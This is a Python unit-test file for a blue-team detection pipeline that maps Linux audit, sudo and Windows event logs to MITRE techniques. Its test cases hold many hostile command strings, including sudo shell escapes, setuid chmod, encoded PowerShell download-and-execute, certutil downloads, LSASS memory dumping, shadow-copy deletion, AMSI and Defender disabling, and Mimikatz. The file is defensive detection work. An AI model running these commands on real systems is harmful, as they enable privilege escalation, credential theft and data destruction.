"""Windows, Linux and logon-graph detection added for M05-02, M05-03 and M06-02."""
import json
import random
import time
import unittest

from blue import simulate as s
from blue.detect import extract, rules
from blue.lateral import movements
from blue.normalize import ParseError, attribute_actors, normalize
from tests.common import pipeline

T = s.START + 10.0
SYSMON = "Microsoft-Windows-Sysmon"
# Copied from the lab VM (Ubuntu 24.04), shortened. The 0x1D byte is really there.
REAL = [
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244010.769:1166): arch=c000003e syscall=257 success=yes exit=3 auid=1000 uid=0 ses=53 comm="tee" exe="/usr/bin/tee" subj=unconfined key="systemd_persist"\x1dARCH=x86_64 SYSCALL=openat AUID="labadmin" UID="root"',
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244010.776:1169): arch=c000003e syscall=42 success=no exit=-111 auid=1000 uid=1000 ses=53 comm="bash" exe="/usr/bin/bash" subj=unconfined key="outbound"\x1dARCH=x86_64 SYSCALL=connect AUID="labadmin" UID="labadmin"',
    'node=blue-lab-ubuntu type=SOCKADDR msg=audit(1798244010.776:1169): saddr=0200115CC0A838010000000000000000\x1dSADDR={ saddr_fam=inet laddr=192.168.56.1 lport=4444 }',
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244011.814:1175): arch=c000003e syscall=263 success=yes exit=0 auid=1000 uid=0 ses=53 comm="rm" exe="/usr/bin/rm" subj=unconfined key="systemd_persist"\x1dARCH=x86_64 SYSCALL=unlinkat AUID="labadmin" UID="root"',
]


def events(logs):
    return attribute_actors([normalize(*x) for x in logs])


def techniques(logs):
    return [h[0] for h in rules(events(logs))]


class Linux(unittest.TestCase):
    def test_real_audit_records(self):
        unit, call, address, removed = events(("linux", x) for x in REAL)
        self.assertEqual((unit.kind, unit.user, unit.mitre_hint), ("systemd_write", "labadmin", "T1543.002"))
        self.assertEqual((call.kind, call.process, call.dst_ip, call.attrs["port"]), ("connect", "bash", "192.168.56.1", 4444))
        self.assertEqual((address.user, removed.kind), ("labadmin", "audit_other"))
        self.assertEqual(techniques(("linux", x) for x in REAL), ["T1059.004"])
        self.assertEqual(techniques([("linux", REAL[2]), ("linux", REAL[1])]), ["T1059.004"])      # records may arrive in either order
        self.assertEqual(techniques([("linux", REAL[1])]), [])                                     # no address, no claim

    def test_local_and_non_ip_sockets_are_ignored(self):
        with self.assertRaises(ParseError):
            normalize("linux", REAL[2].replace("inet", "local"))
        self.assertEqual(techniques(s.connect(T, "u", "recon-db", "bash", "127.0.0.1", 9)), [])
        f = extract(events(s.connect(T, "u", "recon-db", "curl", "10.10.0.30", 443) + s.connect(T + 1, "u", "recon-db", "curl", "10.10.0.30", 4444)))
        self.assertEqual(f["odd_outbound"], 1)

    def test_systemd_needs_a_suspicious_session(self):
        login = lambda ok: s.ssh(T + ok, "u", "10.20.0.9", bool(ok), "recon-db")
        self.assertEqual(techniques([login(1), s.unit(T + 5, "u", "recon-db")]), [])
        self.assertEqual(techniques([login(0), login(1), s.unit(T + 5, "u", "recon-db")]), ["T1543.002"])


class Privilege(unittest.TestCase):
    """T1548. The audit records are copied from the lab VM, shortened."""
    STAMP = "node=blue-lab-ubuntu type=%s msg=audit(1798249884.971:3329): "
    SETUID = [("linux", STAMP % "SYSCALL" + 'arch=c000003e syscall=268 success=yes exit=0 a2=9ed auid=1000 uid=1000 comm="chmod" exe="/usr/bin/chmod" key="setuid_bit"\x1dARCH=x86_64 SYSCALL=fchmodat AUID="labadmin" UID="labadmin"'),
              ("linux", STAMP % "CWD" + 'cwd="/tmp"'), ("linux", STAMP % "PATH" + 'item=0 name="blue-t" inode=262184 mode=0100755 nametype=NORMAL\x1dOUID="labadmin"')]

    def test_sudo_commands(self):
        for command, want in {
            "/usr/bin/find /etc/hostname -exec /bin/sh -c id ;": "T1548.003", "/usr/bin/vim -c :!/bin/sh": "T1548.003", "/usr/bin/awk BEGIN {system(\"/bin/sh\")}": "T1548.003",
            "/usr/bin/env X=1 /bin/bash": "T1548.003", "/usr/bin/python3 -c import pty; pty.spawn(\"/bin/sh\")": "T1548.003", "/tmp/update": "T1548.003",
            "/usr/bin/tar -cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh": "T1548.003",
            "/usr/bin/chmod u+s /tmp/x": "T1548.001", "/usr/bin/chmod 4755 /tmp/x": "T1548.001", "/usr/bin/chmod -v 04755 /tmp/x": "T1548.001", "/usr/bin/install -m 4755 /usr/bin/true /tmp/x": "T1548.001",
            "/usr/bin/bash": None, "/usr/bin/su -": None, "/usr/bin/find /srv -name run.sh -exec chmod +x {} ;": None, "/usr/bin/env X=1 ./deploy.sh": None, "/usr/bin/env X=1 bash deploy.sh": None,
            "/usr/bin/chmod 2775 /srv/share": None, "/usr/bin/chmod 755 /srv/a": None, "/usr/bin/chmod 0644 /srv/4755": None, "/usr/bin/chmod +x a.sh": None, "/usr/bin/chmod g+s /srv/share": None,
            "/usr/bin/vim /etc/hosts": None, "/usr/bin/awk {print $1} /etc/hosts": None, "/usr/bin/python3 manage.py exec": None, "/usr/bin/tar -cf /srv/a.tar /srv/a": None,
            "/usr/bin/ls /tmp/": None, "/usr/bin/systemctl restart ssh": None}.items():
            self.assertEqual(normalize(*s.sudo(T, "u", "recon-db", command)).mitre_hint, want, command)
        other = s.sudo(T, "u", "recon-db", "/usr/bin/env /bin/sh")
        self.assertIsNone(normalize("linux", other[1].replace("USER=root", "USER=www")).mitre_hint)      # not root, so nothing was gained

    def test_refused_requests(self):
        for text in ("user NOT in sudoers", "command not allowed", "3 incorrect password attempts", "a password is required"):
            e = normalize("linux", s.refused(T, "u", "recon-db", "/usr/bin/env /bin/sh")[1].replace("command not allowed", text))
            self.assertEqual((e.kind, e.user, e.mitre_hint), ("sudo_refused", "u", None))
        logs = [s.refused(T + i, "u", "recon-db", "/usr/bin/id") for i in range(3)]
        self.assertEqual((techniques(logs[:2]), techniques(logs)), ([], ["T1548.003"]))
        self.assertEqual(extract(events(logs))["sudo_commands"], 0)

    def test_setuid_file(self):
        call, _, path = got = events(self.SETUID)
        self.assertEqual((call.kind, call.user, path.kind, path.user, path.attrs["path"]), ("setuid_bit", "labadmin", "setuid_path", "labadmin", "blue-t"))
        (technique, _, evidence), = rules(got)
        self.assertEqual((technique, len(evidence)), ("T1548.001", 2))
        self.assertEqual(techniques(self.SETUID[::-1]), ["T1548.001"])
        self.assertEqual(techniques(self.SETUID[1:]), [])         # a file name alone proves nothing
        self.assertEqual(extract(got)["privilege_changes"], 1)

    def test_sudo_rules_need_a_suspicious_session(self):
        login = lambda ok: s.ssh(T + ok, "u", "10.20.0.9", bool(ok), "recon-db")
        self.assertEqual(techniques([login(1), s.sudoers(T + 5, "u", "recon-db")]), [])
        self.assertEqual(techniques([login(0), login(1), s.sudoers(T + 5, "u", "recon-db")]), ["T1548.003"])
        source, raw = s.sudoers(T + 5, "u", "recon-db", "rm")
        self.assertEqual(techniques([login(0), login(1), (source, raw.replace("openat", "unlinkat"))]), [])

    def test_a_person_decides_about_the_machine(self):
        p = pipeline()
        p.ingest([s.ssh(T, "u", "10.20.0.9", True, "support-assistant"), *s.setuid(T + 5, "u", "support-assistant", "/tmp/.x")])
        i, = p.incidents.values()
        self.assertIn("T1548.001", i["techniques"])
        self.assertIn(("isolate_host", "support-assistant", "pending_approval"), {(a.intent, a.target, a.status) for a in i["actions"]})
        self.assertIn("/tmp/.x", json.dumps(i["explanation"]["evidence"]))      # the analyst sees which file


class Windows(unittest.TestCase):
    def test_commands(self):
        for command, want in {
            "powershell.exe -NoP -Enc SQBFAFgAIAAoAE4AZQB3AC0A": "T1059.001", 'p^owershell -e "SQBFAFgAIAAoAE4AZQB3AC0A"': "T1059.001",
            "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x')": "T1059.001",
            r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\t.dmp full": "T1003.001", "vssadmin delete shadows /all /quiet": "T1490",
            "wmic /node:10.10.0.5 process call create calc.exe": "T1047", "certutil.exe -urlcache -split -f http://x/a a.exe": "T1105", "net user bob P4ss /add": "T1136.001",
            "powershell.exe -ExecutionPolicy Bypass -File C:\\deploy.ps1": None, "powershell -Encoding utf8 Get-Content a.txt": None, "net user bob": None, "net use z: /add": None,
            "certutil -verify cert.cer": None, "wmic process list": None, "vssadmin list shadows": None, "": None}.items():
            self.assertEqual(normalize(*s.proc(T, "u", "app01", command or " x")).mitre_hint, want, command)

    def test_persistence_events(self):
        make = lambda i, provider=None, **data: normalize("windows", json.dumps({"TimeCreated": "2026-12-01T00:00:10+00:00", "EventID": i, "Computer": "APP01", "EventData": data} | ({"Provider": provider} if provider else {})))
        run = r"HKU\S-1-5-21\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\x"
        for e, kind, user in (
            (make(13, SYSMON, TargetObject=run, Details="a.exe", User="LAB\\Bob", Image="reg.exe"), "registry_run", "bob"),
            (make(13, SYSMON, TargetObject=r"HKLM\SOFTWARE\App\Setting", Details="1", User="LAB\\Bob"), "registry_other", "bob"),
            (make(4657, ObjectName=r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", ObjectValueName="x", NewValue="a.exe", SubjectUserName="Bob"), "registry_run", "bob"),
            (make(20, SYSMON, Name="x", Destination="a.exe", User="LAB\\Bob"), "wmi_persist", "bob"),
            (make(4698, TaskName="\\x", TaskContent="<x/>", SubjectUserName="Bob"), "task_create", "bob"),
            (make(7045, "Service Control Manager", ServiceName="x", ImagePath="a.exe"), "service_install", None),
            (make(1, SYSMON, CommandLine="vssadmin delete shadows /all", Image="vssadmin.exe", User="LAB\\Bob"), "process_start", "bob")):
            self.assertEqual((e.kind, e.user, e.host_id), (kind, user, "app01"))
        for i, provider in ((1, None), (13, None), (20, "Other"), (4624, SYSMON)):       # the same number from another provider means something else
            with self.assertRaises(ParseError):
                make(i, provider)

    def test_service_and_task_commands(self):
        for command, want in {
            r'schtasks /create /tn Updater /tr "C:\Users\Public\a.exe" /sc minute': "T1053.005", r"schtasks.exe /Create /S 10.10.0.61 /TN x /TR notepad.exe": "T1053.005",
            r"schtasks /create /tn x /tr 'powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A'": "T1053.005", r"sc.exe \\files01 create x binPath= C:\x.exe": "T1543.003",
            r'sc create x binPath= "cmd.exe /c whoami"': "T1543.003", r"sc config spooler binpath= C:\Windows\Temp\a.exe": "T1543.003",
            r'schtasks /create /tn Backup /tr "powershell.exe -File C:\Scripts\backup.ps1" /sc daily': None, r"schtasks /query /s files01": None, r"schtasks /run /tn Backup": None,
            r'sc create App binPath= "C:\Program Files\App\app.exe" start= auto': None, r"sc query spooler": None, r"sc \\files01 query": None, r"sc config spooler start= disabled": None,
            r"C:\tools\disc create x": None}.items():
            self.assertEqual(normalize(*s.proc(T, "u", "app01", command)).mitre_hint, want, command)
        make = lambda parent, image: normalize("windows", json.dumps({"TimeCreated": "2026-12-01T00:00:10+00:00", "EventID": 4688, "Computer": "APP01", "EventData": {"NewProcessName": image, "ParentProcessName": parent, "CommandLine": "x"}}))
        services, shell = r"C:\Windows\System32\services.exe", r"C:\Windows\System32\cmd.exe"
        self.assertEqual([make(services, shell).mitre_hint, make(services, r"C:\Windows\System32\svchost.exe").mitre_hint, make(r"C:\Windows\explorer.exe", shell).mitre_hint], ["T1543.003", None, None])

    def test_odd_services_and_tasks(self):
        login = [s.logon(T, "u", "10.20.0.9", True, "app01")]
        found = lambda how, value: techniques(login + [s.persist(T + 5, "u", "app01", how, value)])
        for value in (r"%COMSPEC% /Q /c echo x ^> \\127.0.0.1\C$\__output", r'"C:\Windows\System32\cmd.exe" /c a', "powershell.exe -File C:\\a.ps1", r"%SystemRoot%\PSEXESVC.exe", r"C:\Temp\a.exe"):
            self.assertEqual(found("service", value), ["T1543.003"], value)
        for value in (r"C:\Program Files\App\app.exe --cmd run", r"%SystemRoot%\system32\svchost.exe -k netsvcs", r"C:\Data\temp\app.exe", r"\??\C:\Windows\system32\drivers\a.sys"):
            self.assertEqual(found("service", value), [], value)
        for value, want in ((r"powershell.exe</Command><Arguments>-File C:\Scripts\backup.ps1</Arguments>", []), ("cmd.exe", []), ("mshta.exe</Command><Arguments>http://x/a.hta</Arguments>", ["T1053.005"]),
                            ("powershell.exe</Command><Arguments>-e SQBFAFgAIAAoAE4AZQB3AC0A</Arguments>", ["T1053.005"])):
            self.assertEqual(found("task", value), want, value)
        described = "<Description>" + r"clears C:\Windows\Temp\ " * 400 + "</Description>"
        self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", "task", f"a.exe</Command>{described}<Command>b.exe")]), [])      # only what is started counts
        self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", "task", f"a.exe</Command>{described}<Command>C:\\Users\\Public\\b.exe")]), ["T1053.005"])

    def test_service_in_the_registry(self):
        make = lambda image: normalize("windows", json.dumps({"TimeCreated": "2026-12-01T00:00:10+00:00", "EventID": 13, "Computer": "APP01", "Provider": SYSMON,
                                                             "EventData": {"TargetObject": r"HKLM\System\CurrentControlSet\Services\x\ImagePath", "Details": image}}))
        self.assertEqual([make("cmd.exe /c a").mitre_hint, make(r"C:\Program Files\App\app.exe").kind], ["T1543.003", "registry_other"])

    def script(self, text, at=5, host="APP01"):
        return "windows", json.dumps({"TimeCreated": f"2026-12-01T00:00:{at:02}+00:00", "EventID": 4104, "Computer": host, "Provider": "Microsoft-Windows-PowerShell", "EventData": {"ScriptBlockText": text, "Path": ""}})

    def test_scripts(self):
        for text, want in {
            "$c = New-Object Net.WebClient\nIEX $c.DownloadString('http://x/a')": "T1059.001", "iwr http://x/a | iex": "T1059.001", "I`E`X (New-Object Net.WebClient).('Down'+'loadString')('http://x')": "T1059.001",
            "[Reflection.Assembly]::Load([Convert]::FromBase64String($a))": "T1059.001", "Invoke-Mimikatz -DumpCreds": "T1003.001", "[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')": "T1562.001",
            "Set-MpPreference -DisableRealtimeMonitoring $true": "T1562.001", "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }": "T1490",
            "New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $s": "T1558.003", "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList calc": "T1047",
            "vssadmin delete shadows /all": "T1490",
            "Invoke-WebRequest https://x/setup.msi -OutFile setup.msi": None, "Get-WmiObject Win32_Process": None, "Get-WmiObject Win32_ShadowCopy | Format-Table": None, "Set-MpPreference -DisableRealtimeMonitoring $false": None,
            "$index = 1; Invoke-RestMethod https://x/api": None, "Get-Service | Where-Object Status -eq Running": None, "": None}.items():
            e = normalize(*self.script(text))
            self.assertEqual((e.kind, e.host_id, e.mitre_hint), ("script", "app01", want), text)

    def test_script_reaches_the_analyst(self):
        p = pipeline()
        p.ingest([self.script("# harmless line\n" * 1500 + "Invoke-Mimikatz -DumpCreds", host="DC01")])
        i, = p.incidents.values()
        self.assertEqual((i["label"], i["techniques"]), ("uncertain", ["T1003.001"]))
        self.assertIn("Invoke-Mimikatz", i["explanation"]["evidence"][0]["raw_log"])       # not only the harmless start
        self.assertIn(("isolate_host", "dc01"), {(a.intent, a.target) for a in i["actions"]})
        self.assertFalse(p.soar.enforced)

    def test_harmless_scripts_are_quiet_and_kept_short(self):
        p = pipeline()
        p.ingest([self.script("Get-Service\n" * 2000, at) for at in range(40)])
        self.assertFalse(p.incidents)
        self.assertLessEqual(max(len(e.raw_log) for e in p.events), 2000)

    def test_hostile_scripts_do_not_stall_the_parser(self):
        for text in ("powershell -e ", "schtasks /tr ", "schtasks /s /create ", "sc \\\\x create binpath= ", "new-service -b ", "iex ", "' + ", "lsass ", "wmic ", "set-mppreference ", "net user ", "a\n", "' ", "net.sockets.tcpclient "):
            began = time.perf_counter()
            normalize(*self.script(text * (60000 // len(text))))
            self.assertLess(time.perf_counter() - began, 2, text)

    def test_xml_provider(self):
        xml = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
               "<TimeCreated SystemTime='2026-12-01T00:00:10.1234567Z'/><Computer>APP01.lab.local</Computer></System><EventData><Data Name='CommandLine'>vssadmin delete shadows</Data>"
               "<Data Name='User'>LAB\\Bob</Data></EventData></Event>")
        self.assertEqual((normalize("windows", xml).mitre_hint, normalize("windows", xml).user), ("T1490", "bob"))

    def test_autostart_rules(self):
        login = [s.logon(T, "u", "10.20.0.9", True, "app01")]
        for how, technique in (("run_key", "T1547.001"), ("task", "T1053.005"), ("service", "T1543.003")):
            self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", how, r"C:\Program Files\App\a.exe")]), [])
            self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", how, r"C:\Users\Public\a.exe")]), [technique])
        self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", "wmi", "a.exe")]), ["T1546.003"])


class Graph(unittest.TestCase):
    hop = staticmethod(lambda t, a, b, user="u": s.ssh(s.START + t, user, a, True, b))
    names = staticmethod(lambda ip: {ip: h for h, ip in s.SERVERS.items()}.get(ip, ip))

    def run_graph(self, logs):
        return [c for cs in movements(events(logs), self.names).values() for c in cs]

    def test_chain(self):
        a, b = self.hop(0, "10.20.0.9", "support-assistant"), self.hop(600, "10.10.0.40", "recon-db", "other")
        c, = self.run_graph([a, b])
        self.assertIn("10.20.0.9 -> support-assistant -> recon-db", c.reason)
        self.assertEqual((c.technique, len(c.evidence), c.features[0]["value"]), ("T1021.004", 2, 2))
        self.assertEqual(self.run_graph([a]), [])
        self.assertEqual(self.run_graph([self.hop(700, "10.20.0.9", "support-assistant"), b]), [])      # wrong order in time
        self.assertEqual(self.run_graph([a, self.hop(5 * 3600, "10.10.0.40", "recon-db")]), [])         # too far apart
        self.assertEqual(self.run_graph([a, self.hop(60, "10.10.0.40", "support-assistant")]), [])      # to itself
        self.assertEqual(self.run_graph([a, self.hop(600, "10.10.0.40", "recon-db", "web$")]), [])      # machine account

    def test_known_routes_are_quiet(self):
        self.assertEqual(len(self.run_graph(s.campaign(random.Random(1), s.START, "10.20.0.9", "day_jump"))), 1)       # first day only
        self.assertEqual(self.run_graph(s.campaign(random.Random(1), s.START, "10.20.0.9", "day_users")), [])

    def test_fan_out(self):
        logs = [self.hop(i * 60, "10.20.0.9", h) for i, h in enumerate(sorted(s.SERVERS))]
        c, = self.run_graph(logs)
        self.assertEqual(c.features[0]["value"], 6)
        self.assertEqual(self.run_graph(logs[:3]), [])

    def test_pipeline_warns_about_the_origin_and_the_stepping_stone(self):
        p = pipeline()
        p.ingest([self.hop(0, "10.20.0.9", "support-assistant")])
        self.assertFalse(p.incidents)
        p.ingest([self.hop(600, "10.10.0.40", "recon-db", "other")])       # comes from another address, in another batch
        i, = p.incidents.values()
        r = p.record(i)
        self.assertEqual((i["actor"], i["label"], r["mitre_technique_ids"]), ("10.20.0.9", "uncertain", ["T1021.004"]))
        self.assertEqual({(a.intent, a.target, a.status) for a in i["actions"]}, {("isolate_host", "support-assistant", "pending_approval"), ("block_ip", "10.20.0.9", "pending_approval")})
        self.assertFalse(p.soar.enforced)


class Knowledge(unittest.TestCase):
    def test_every_technique_has_advice(self):
        from blue.normalize import COMMANDS, PERSISTENCE, PRIVILEGE, ROOT_TRICKS, SCRIPTS
        from blue.triage import KB
        used = {t for t, _ in COMMANDS + SCRIPTS} | {t for t, _ in PERSISTENCE.values()} | set(PRIVILEGE.values()) | {t for t, _ in ROOT_TRICKS} | {"T1059.004", "T1021", "T1021.004"}
        self.assertLessEqual(used, {k["id"] for k in KB})


if __name__ == "__main__":
    unittest.main()
